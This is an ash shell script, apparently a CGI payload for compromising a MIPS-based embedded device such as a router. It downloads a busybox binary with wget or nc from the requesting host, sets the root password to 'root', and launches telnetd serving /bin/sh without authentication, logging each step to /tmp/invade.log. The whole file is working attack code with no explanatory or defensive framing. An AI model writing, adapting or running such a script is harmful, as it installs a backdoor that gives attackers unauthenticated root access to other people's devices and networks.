#!/bin/ash
L=/tmp/invade.log
H="$REMOTE_ADDR"
P="$QUERY_STRING"
echo "== invade start H=$H P=$P date=$(date) ==" > $L
id >> $L 2>&1
uname -a >> $L 2>&1
cd /tmp
rm -f /tmp/busybox
wget -q -O /tmp/busybox "http://$H:$P/busybox-mipsel" >> $L 2>&1
echo "wget_rc=$?" >> $L
ls -l /tmp/busybox >> $L 2>&1
if [ ! -s /tmp/busybox ]; then
  echo "busybox-mipsel" | nc $H $P > /tmp/busybox 2>>$L
  echo "nc_rc=$?" >> $L
fi
chmod +x /tmp/busybox >> $L 2>&1
printf 'root\nroot\n' | passwd root >> $L 2>&1
echo "passwd_rc=$?" >> $L
/tmp/busybox telnetd -l /bin/sh >> $L 2>&1
echo "telnetd_sh_rc=$?" >> $L
sleep 1
if ! netstat -ln 2>/dev/null | grep -q ':23 '; then
  /tmp/busybox telnetd >> $L 2>&1
  echo "telnetd_plain_rc=$?" >> $L
fi
sleep 1
netstat -ln 2>/dev/null | grep ':23 ' >> $L 2>&1
echo "== invade end ==" >> $L
